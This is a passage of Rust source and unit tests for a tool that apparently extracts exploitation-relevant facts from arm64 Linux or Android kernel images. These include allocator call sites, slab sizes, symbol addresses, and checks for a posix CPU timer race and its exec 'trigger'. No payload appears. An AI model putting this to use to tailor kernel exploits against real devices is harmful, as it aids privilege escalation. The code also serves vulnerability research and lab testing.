                            .insert("task_alloc_size".to_string(), Source::Slabinfo);
                    }
                    TaskSlabOutcome::Overridden(value) => {
                        analysis.warnings.push(format!(
                            "timer: task_alloc_size: runtime slab size {value} supersedes the \
                             dynamic default {} (no settled boot command line)",
                            sizes.task_bytes
                        ));
                        sizes.task_bytes = value;
                        analysis
                            .sources
                            .insert("task_alloc_size".to_string(), Source::Slabinfo);
                    }
                }
            } else {
                if sizes.task_bytes != 0 && slab < sizes.task_bytes {
                    return Err(ExtractError::new(format!(
                        "task_struct objsize {slab} is below the derived size {}",
                        sizes.task_bytes
                    )));
                }
                if sizes.task_bytes == 0 {
                    sizes.task_bytes = slab;
                    analysis
                        .sources
                        .insert("task_alloc_size".to_string(), Source::Slabinfo);
                } else if sizes.task_bytes == slab {
                    // The slab's objsize is the allocation side; it equals the
                    // struct size only when SLUB does not round.
                    analysis
                        .corroborated
                        .insert("task_alloc_size".to_string(), Source::Slabinfo);
                }
            }
        }
    }

    // Probe values the tool measured: the sites must agree with the image.
    if let (Some(site), Some(measured)) = (
        analysis.site("timer_site_lower_21bit"),
        runtime.probe.get("timer_site_low21"),
    ) {
        if site != *measured {
            return Err(ExtractError::new(format!(
                "runtime timer_site_low21 {measured:#x} disagrees with the image's {site:#x}"
            )));
        }
        analysis
            .corroborated
            .insert("timer_site_lower_21bit".to_string(), Source::Runtime);
    }
    if let (Some(site), Some(measured)) = (
        analysis.site("task_alloc_site_lower_21bit"),
        runtime.probe.get("copy_process_low21"),
    ) {
        if site != *measured {
            return Err(ExtractError::new(format!(
                "runtime copy_process_low21 {measured:#x} disagrees with the image's {site:#x}"
            )));
        }
        analysis
            .corroborated
            .insert("task_alloc_site_lower_21bit".to_string(), Source::Runtime);
    }

    Ok(())
}

/// The strict entry point used by the lab registry (BTF required).
pub fn derive(image: &Path) -> Result<Facts> {
    let boot = BootImage::load(image)?;
    let btf_blob = boot.embedded_btf_at();
    let btf = btf_blob
        .as_ref()
        .map(|(_, blob)| Btf::new(blob))
        .transpose()?;
    let ks = kallsyms_finder::recover(
        &boot.kernel,
        btf_blob
            .as_ref()
            .map(|(offset, blob)| (*offset, blob.len())),
    )?;
    let analysis = analyze(
        &boot.kernel,
        boot.release(),
        &ks,
        btf.as_ref(),
        &Options::default(),
    )?;
    facts_from_analysis(&analysis)
}

/// Convert a completed analysis into the `Facts` the lab registry needs.
/// Every field must be image-derived (or, with explicit options, labelled).
pub fn facts_from_analysis(analysis: &Analysis) -> Result<Facts> {
    if !analysis.has_btf {
        return Err(ExtractError::new(
            "kernel carries no embedded BTF; --add needs the full layout",
        ));
    }
    let release = analysis
        .release
        .clone()
        .ok_or_else(|| ExtractError::new("image carries no kernel release string"))?;
    let sites = analysis
        .sites
        .ok_or_else(|| ExtractError::new("trace sites not derived"))?;
    let layout = analysis
        .layout
        .ok_or_else(|| ExtractError::new("BTF layout not derived"))?;
    let sizes = analysis
        .sizes
        .ok_or_else(|| ExtractError::new("sizes not derived"))?;
    let order = analysis
        .order
        .clone()
        .ok_or_else(|| ExtractError::new("begin_new_exec not recognised"))?;
    let del = analysis
        .del
        .clone()
        .ok_or_else(|| ExtractError::new("posix_cpu_timer_del not recognised"))?;
    let mut data_symbols = BTreeMap::new();
    for (macro_name, symbol) in DATA_SYMBOLS {
        let value = analysis
            .data_symbols
            .get(*macro_name)
            .copied()
            .flatten()
            .ok_or_else(|| ExtractError::new(format!("kallsyms has no unique symbol {symbol}")))?;
        data_symbols.insert((*macro_name).to_string(), value);
    }
    Ok(Facts {
        release: Some(release),
        text_base: analysis.text_base.unwrap_or(0),
        sites,
        data_symbols,
        layout,
        sizes,
        order,
        del,
        verdict: analysis.verdict.clone(),
    })
}

// ---------------------------------------------------------------------------
// tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;

    fn code(start: u64, lines: &[&str]) -> Code {
        Code {
            start,
            lines: lines.iter().map(|line| (*line).to_string()).collect(),
        }
    }

    fn symbols(pairs: &[(&str, u64)]) -> Symbols {
        let base = 0xffff_ffc0_8000_0000u64;
        let mut table = BTreeMap::new();
        table.insert("_text".to_string(), 0u64);
        for (name, rel) in pairs {
            table.insert((*name).to_string(), *rel);
        }
        let mut sorted: Vec<u64> = table.values().copied().collect();
        sorted.sort_unstable();
        sorted.dedup();
        Symbols {
            text_base: base,
            table,
            sorted,
        }
    }

    #[test]
    fn killable_read_lock_is_the_sigkill_trigger() {
        // 6.1.138 exec_mmap: the inlined mmap_read_lock_killable.
        let syms = symbols(&[("down_read_killable", 0x100)]);
        let body = code(
            0x1000,
            &[
                "add x0, x19, #0x60",
                "bl 0x100",
                "cbz w0, 0x1010",
                "mov w22, w0",
            ],
        );
        let check = trigger_in(&body, &syms, "exec_mmap").unwrap();
        assert_eq!(check.shape, TriggerShape::Killable);
        assert_eq!(
            check.lock_call.as_ref().map(|(name, at)| (name.as_str(), *at)),
            Some(("down_read_killable", 0x1004))
        );
    }

    #[test]
    fn core_state_read_lock_is_the_coredump_trigger() {
        // 5.10.236 exec_mmap: non-killable __down_read then old_mm->core_state.
        let syms = symbols(&[("__down_read", 0x200), ("down_read", 0x201)]);
        let body = code(
            0x1000,
            &[
                "add x22, x19, #0x70",
                "mov x0, x22",
                "bl 0x200",
                "ldr x8, [x19, #0x330]",
                "cbnz x8, 0x1100",
                "b 0x1018",
            ],
        );
        let check = trigger_in(&body, &syms, "exec_mmap").unwrap();
        assert_eq!(check.shape, TriggerShape::CoreState);
        assert_eq!(check.core_state_test, Some(0x100c));
    }

    #[test]
    fn dynamic_task_slab_runtime_reconciliation() {
        // Bootarg says sizeof 4736 + 512 = 5248; the device slab agrees or
        // rounds up to the cache line.
        assert_eq!(
            reconcile_dynamic_task_slab(4736, 5248, true, 5248, 1280).unwrap(),
            TaskSlabOutcome::Corroborated
        );
        assert_eq!(
            reconcile_dynamic_task_slab(4736, 4736 + 100, true, 4864, 1280).unwrap(),
            TaskSlabOutcome::Corroborated
        );
        // A slab smaller than the bootarg-derived size (the QEMU run without
        // the bootarg) is refused, not silently overridden.
        let err = reconcile_dynamic_task_slab(4736, 5248, true, 4736, 1280).unwrap_err();
        assert!(err.to_string().contains("disagrees"), "{err}");
        // No settled cmdline: a measured slab above sizeof is adopted.
        assert_eq!(
            reconcile_dynamic_task_slab(4736, 4736, false, 5248, 1280).unwrap(),
            TaskSlabOutcome::Overridden(5248)
        );
        // No settled cmdline and the measured slab equals sizeof: default ok.
        assert_eq!(
            reconcile_dynamic_task_slab(4736, 4736, false, 4736, 1280).unwrap(),
            TaskSlabOutcome::Corroborated
        );
        // Out of the configured dynamic range on either side.
        let err = reconcile_dynamic_task_slab(4736, 4736, false, 4735, 1280).unwrap_err();
        assert!(err.to_string().contains("outside the dynamic range"), "{err}");
        let err = reconcile_dynamic_task_slab(4736, 4736, false, 6017, 1280).unwrap_err();
        assert!(err.to_string().contains("outside the dynamic range"), "{err}");
    }

    #[test]
    fn rwsem_slow_path_with_core_state_matches() {
        // 5.15.194 exec_mmap: trylock then the non-killable slow path.
        let syms = symbols(&[
            ("rwsem_read_trylock", 0x300),
            ("rwsem_down_read_slowpath", 0x400),
        ]);
        let body = code(
            0x1000,
            &[
                "bl 0x300",
                "tbnz w0, #0x0, 0x1018",
                "mov w2, #0x2",
                "bl 0x400",
                "nop",
                "ldr x8, [x19, #0x330]",
                "add x23, x21, #0x7f0",
                "cbz x8, 0x1020",
            ],
        );
        let check = trigger_in(&body, &syms, "exec_mmap").unwrap();
        assert_eq!(check.shape, TriggerShape::CoreState);
        assert_eq!(check.core_state_test, Some(0x1014));
    }

    #[test]
    fn a_body_without_a_read_lock_has_no_trigger_evidence() {
        let syms = symbols(&[("down_read_killable", 0x100)]);
        let body = code(0x1000, &["bl 0x200", "ret"]);
        assert!(trigger_in(&body, &syms, "exec_mmap").is_none());
        let none = check_trigger_shape(&[], &symbols(&[]));
        assert_eq!(none.shape, TriggerShape::Unknown);
        assert_eq!(none.function, "none");
    }

    #[test]
    fn lto_suffixed_names_resolve_only_when_unique() {
        let syms = symbols(&[
            ("posix_cpu_timer_del.llvm.123", 0x20),
            ("dup_task_struct.llvm.7", 0x30),
            ("dup_task_struct.llvm.9", 0x40),
        ]);
        assert_eq!(syms.rel("posix_cpu_timer_del"), Some(0x20));
        assert_eq!(syms.rel("dup_task_struct"), None);
        assert_eq!(syms.rel("absent"), None);
    }

    #[test]
    fn timer_site_is_the_allocator_return_address() {
        // do_timer_create+0x84..0x94 from a 6.12.69 Android image.
        let body = code(
            0x35_782c,
            &[
                "adrp x8, 0x285f000",
                "mov w1, #0xdc0",
                "ldr x0, [x8, #0x3f0]",
                "bl 0x1419dc",
                "mov x19, x0",
            ],
        );
        let site = find_cache_alloc_site(&body, 0x28_5f3f0, &[0x14_19dc]).unwrap();
        assert_eq!(site, 0x35_783c);
        assert_eq!(site & LOW21_MASK, 0x15_783c);
    }

    #[test]
    fn task_site_uses_the_node_allocator() {
        let body = code(
            0x0f_430c,
            &[
                "adrp x8, 0x2836000",
                "mov w1, #0xcc0",
                "mov w2, w26",
                "ldr x0, [x8, #0x6c8]",
                "bl 0x1415d8",
                "mov x20, x0",
            ],
        );
        let site = find_cache_alloc_site(&body, 0x28_366c8, &[0x14_15d8]).unwrap();
        assert_eq!(site, 0x0f_4320);
    }

    #[test]
    fn a_move_through_register_keeps_the_allocation_match() {
        // 5.10.236 dup_task_struct: the cache lands in x8, then x0.
        let body = code(
            0x1000,
            &[
                "adrp x23, 0x2990000",
                "ldr x8, [x23, #0x180]",
                "mov w21, w1",
                "mov x20, x0",
                "mov w1, #0xcc0",
                "mov x0, x8",
                "bl 0x4e6d10",
            ],
        );
        let site = find_cache_alloc_site(&body, 0x299_0180, &[0x4e_6d10]).unwrap();
        assert_eq!(site, 0x101c);
    }

    #[test]
    fn adrp_add_pairs_are_followed() {
        let body = code(
            0x1000,
            &[
                "adrp x9, 0x285f000",
                "add x9, x9, #0x3f0",
                "ldr x0, [x9]",
                "bl 0x100",
            ],
        );
        let site = find_cache_alloc_site(&body, 0x28_5f3f0, &[0x100]).unwrap();
        assert_eq!(site, 0x1010);
    }

    #[test]
    fn a_reused_register_drops_the_stale_add_address() {
        // 6.12.23 do_timer_create+0x9c..0xb0: x8 first holds an add-derived
        // table address, then a fresh adrp reloads it for posix_timers_cache.
        let body = code(
            0x1000,
            &[
                "adrp x9, 0x1247000",
                "add x9, x9, #0xaf8",
                "adrp x8, 0x1247000",
                "add x8, x8, #0xc78",
                "csel x23, x8, x9, eq",
                "adrp x8, 0x2754000",
                "mov w1, #0xdc0",
                "ldr x0, [x8, #0x970]",
                "bl 0x3dc6e4",
                "mov x19, x0",
            ],
        );
        let site = find_cache_alloc_site(&body, 0x275_4970, &[0x3d_c6e4]).unwrap();
        assert_eq!(site, 0x1024);
    }

    #[test]
    fn a_load_replaces_the_destination_register() {
        // The first load consumes the adrp address; the second must not be
        // read as a second dereference of the same page.
        let body = code(
            0x1000,
            &[
                "adrp x8, 0x2754000",
                "ldr x9, [x8, #0x970]",
                "ldr x0, [x9]",
                "bl 0x3dc6e4",
            ],
        );
        assert!(find_cache_alloc_site(&body, 0x275_4970, &[0x3d_c6e4]).is_none());
    }

    #[test]
    fn wrong_cache_never_matches() {
        let body = code(
            0x1000,
            &["adrp x8, 0x2836000", "ldr x0, [x8, #0x6c8]", "bl 0x100"],
        );
        assert!(find_cache_alloc_site(&body, 0x28_5f3f0, &[0x100]).is_none());
    }

    #[test]
    fn vulnerable_order_cleans_timers_after_task_namespaces() {
        let syms = symbols(&[
            ("unshare_files", 0x10),
            ("set_mm_exe_file", 0x20),
            ("exec_task_namespaces", 0x30),
            ("posix_cpu_timers_exit", 0x40),
            ("exit_itimers", 0x50),
            ("flush_itimer_signals", 0x60),
        ]);
        let body = code(
            0x1000,
            &[
                "bl 0x10", "bl 0x20", "bl 0x30", "bl 0x40", "bl 0x50", "bl 0x60",
            ],
        );
        let order = check_exec_timer_order(&body, &syms);
        assert!(!order.cleanup_first);
        assert_eq!(order.calls[0].0, "unshare_files");
        assert_eq!(order.calls[3].0, "posix_cpu_timers_exit");
    }

    #[test]
    fn fixed_order_cleans_timers_first() {
        let syms = symbols(&[
            ("unshare_files", 0x10),
            ("set_mm_exe_file", 0x20),
            ("exec_task_namespaces", 0x30),
            ("posix_cpu_timers_exit", 0x40),
            ("exit_itimers", 0x50),
        ]);
        let body = code(
            0x2000,
            &["bl 0x40", "bl 0x50", "bl 0x10", "bl 0x20", "bl 0x30"],
        );
        assert!(check_exec_timer_order(&body, &syms).cleanup_first);
    }

    #[test]
    fn null_pid_path_leaves_the_node_queued() {
        // posix_cpu_timer_del around the `pid_task() == NULL` branch.
        let body = code(
            0x5c_0528,
            &[
                "bl 0x9ffe4",
                "ldr x0, [x19, #0xa0]",
                "bl 0x10660c",
                "cbz x0, 0x5c056c",
                "bl 0x1dba1c",
                "cbnz w0, 0x5c052c",
                "bl 0xbaa2c",
                "ldr x0, [x19, #0x98]",
                "bl 0x12842c",
                "bl 0x12ac6b4",
                "ret",
                "dmb ishld",
                "ldr x8, [x19, #0x98]",
                "cbz x8, 0x5c0580",
                "brk #0x800",
                "b 0x5c058c",
                "ldr x8, [x21]",
                "cmp x8, x21",
                "b.ne 0x5c0578",
                "bl 0xbaa2c",
                "b 0x5c05f0",
            ],
        );
        let check = check_posix_cpu_timer_del(
            &body,
            Some(0x10_660c),
            &[Some(0x12_842c)],
            Some(0x0b_aa2c),
        )
        .unwrap();
        assert!(check.leaves_node_queued);
        assert_eq!(check.null_path, 0x5c_056c);
    }

    #[test]
    fn a_null_path_that_dequeues_is_not_vulnerable() {
        let body = code(
            0x1000,
            &[
                "bl 0x100",
                "cbz x0, 0x1014",
                "bl 0x200",
                "ret",
                "bl 0x300",
                "bl 0x400",
                "bl 0x300",
                "ret",
            ],
        );
        let check =
            check_posix_cpu_timer_del(&body, Some(0x100), &[Some(0x400)], Some(0x300)).unwrap();
        assert!(!check.leaves_node_queued);
        assert!(check.dequeues);
        assert_eq!(check.null_path, 0x1014);
    }

    #[test]
    fn inlined_pid_task_null_path_skips_the_dequeue() {
        // 5.10.236 posix_cpu_timer_del: pid_task() is inlined; the task-list
        // head load (ldar) is followed by the NULL branch to the put_pid exit.
        let body = code(
            0x1000,
            &[
                "ldr x8, [x0, #0xa0]",   // 0x1000 pid load
                "cbz x8, 0x1040",        // 0x1004 pid == NULL
                "ldr w9, [x20, #0x30]",  // 0x1008
                "add x8, x8, x9, lsl #3",
                "add x8, x8, #0x10",
                "ldar x8, [x8]",         // 0x1014 the inlined pid_task head
                "cbz x8, 0x1040",        // 0x1018 p == NULL
                "sub x8, x8, x9, lsl #4",
                "sub x21, x8, #0x638",
                "bl 0x5000",             // 0x1024 __lock_task_sighand
                "cbz x0, 0x1060",        // 0x1028
                "bl 0x6000",             // 0x102c rb_erase (the dequeue)
                "ret",
                "nop",
                "nop",
                "nop",
                "ldr w8, [x19, #0x448]", // 0x1040 the NULL path
                "ldr x1, [x20, #0xa0]",
                "cbz x1, 0x1058",
                "bl 0x7000",             // 0x104c kmem_cache_free
                "b 0x1058",              // 0x1050
                "nop",
                "ret",                   // 0x1058
            ],
        );
        let check = check_posix_cpu_timer_del(
            &body,
            Some(0x1767a0),
            &[Some(0xa7b880), Some(0x6000)],
            Some(0x2419bc),
        );
        let check = check.expect("the inlined pid_task branch is recognised");
        assert_eq!(check.null_path, 0x1040);
        assert!(check.leaves_node_queued);
        assert!(!check.dequeues);
    }

    #[test]
    fn inlined_pid_task_with_a_dequeuing_null_path_is_not_vulnerable() {
        let _body = code(
            0x1000,
            &[
                "ldar x8, [x9]",
                "cbz x8, 0x1020",
                "sub x8, x8, x10, lsl #4",
                "ret",
                "bl 0x300", // 0x1010
                "ret",
                "bl 0x400", // 0x1018 (the dequeue)
                "ret",
            ],
        );
        // 0x1020 is past this short body; point the branch at 0x1018 instead.
        let body = Code {
            start: 0x1000,
            lines: vec![
                "ldar x8, [x9]".to_string(),
                "cbz x8, 0x1018".to_string(),
                "sub x8, x8, x10, lsl #4".to_string(),
                "ret".to_string(),
                "bl 0x300".to_string(),
                "ret".to_string(),
                "bl 0x400".to_string(),
                "ret".to_string(),
            ],
        };
        let check =
            check_posix_cpu_timer_del(&body, None, &[Some(0x400)], Some(0x300)).unwrap();
        assert!(check.dequeues);
        assert!(!check.leaves_node_queued);
    }

    #[test]
    fn exec_order_counts_exec_mmap_as_fallible() {
        let syms = symbols(&[
            ("exec_mmap", 0x10),
            ("posix_cpu_timers_exit", 0x40),
            ("exit_itimers", 0x50),
        ]);
        let late = code(0x1000, &["bl 0x10", "bl 0x40", "bl 0x50"]);
        let order = check_exec_timer_order(&late, &syms);
        assert!(order.known);
        assert!(!order.cleanup_first);

        let early = code(0x1000, &["bl 0x40", "bl 0x50", "bl 0x10"]);
        let order = check_exec_timer_order(&early, &syms);
        assert!(order.known);
        assert!(order.cleanup_first);
    }

    #[test]
    fn exec_order_without_an_anchor_is_unknown() {
        let syms = symbols(&[("posix_cpu_timers_exit", 0x40)]);
        let body = code(0x1000, &["bl 0x40"]);
        let order = check_exec_timer_order(&body, &syms);
        assert!(!order.known);
    }

    #[test]
    fn slab_sizes_follow_slub_rules() {
        // Values recorded on the first 6.12.69 target build.
        assert_eq!(plain_cache_size(0x100), 0x100);
        assert_eq!(hwcache_size(0xb8), 0xc0);
        assert_eq!(hwcache_size(0x1440), 0x1440);
    }

}

